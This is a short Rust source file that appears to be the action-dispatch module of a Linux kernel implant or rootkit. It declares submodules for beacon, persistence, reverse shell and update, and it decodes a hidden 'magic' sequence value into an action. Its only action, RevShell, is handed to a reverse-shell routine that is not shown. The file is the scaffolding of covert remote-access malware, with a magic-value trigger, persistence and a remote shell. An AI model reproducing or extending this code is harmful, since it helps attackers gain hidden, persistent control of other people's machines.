#![allow(dead_code)]

use kernel::prelude::*;

pub mod beacon;
pub mod persistence;
pub mod revshell;
pub mod runner;
pub mod test_action;
pub mod update;

pub const SEQ_MAGIC_MASK: u16 = 0xff00;
pub const SEQ_MAGIC: u16 = 0x1400;

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }

    pub const fn from_seq(seq: u16) -> Option<Self> {
        if (seq & SEQ_MAGIC_MASK) != SEQ_MAGIC {
            return None;
        }
        Self::from_code((seq & 0xff) as u8)
    }
}

pub fn dispatch(kind: ActionKind, data: &[u8]) -> Result<()> {
    match kind {
        ActionKind::RevShell => revshell::run(data),
    }
}
